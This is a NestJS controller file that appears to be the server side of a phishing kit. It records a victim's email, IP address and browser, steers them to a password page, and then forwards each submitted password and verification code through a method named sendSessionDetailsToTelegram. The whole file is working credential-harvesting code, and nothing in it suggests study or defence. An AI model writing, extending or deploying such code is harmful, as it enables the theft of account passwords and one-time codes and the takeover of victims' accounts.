import { Controller, Post, Body, Req, Param, Get } from '@nestjs/common';
import type { Request } from 'express';
import { AccountService } from './account.service';

@Controller('account')
export class AccountController {
  constructor(
    private readonly accountService: AccountService,
  ) { }

  @Post('session')
  async createSession(
    @Body('email') email: string,
    @Req() req: Request,
  ) {
    const ipAddress = req.ip ?? 'Unknown';
    const userAgent = req.headers['user-agent'] ?? '';

    const session = await this.accountService.createSession(
      email,
      ipAddress,
      userAgent,
    );

    return {
      sessionId: session.sessionId,
      nextUrl: `/${session.sessionId}/password/`,
    };
  }


  @Get(':sessionId/email')
  async getEmail(
    @Param('sessionId') sessionId: string,
  ) {
    return this.accountService.getEmailBySessionId(sessionId);
  }

  @Post('notify')
  async notifyTelegram(@Body() body: { sessionId: string; password: string }) {
    return this.accountService.sendSessionDetailsToTelegram(
      body.sessionId,
      body.password,
    );
  }

  @Post('sendcode')
  async sendCodeTelegram(@Body() body: { sessionId: string; code: string }) {
    return this.accountService.sendSessionDetailsToTelegram(
      body.sessionId,
      body.code,
    );
  }
}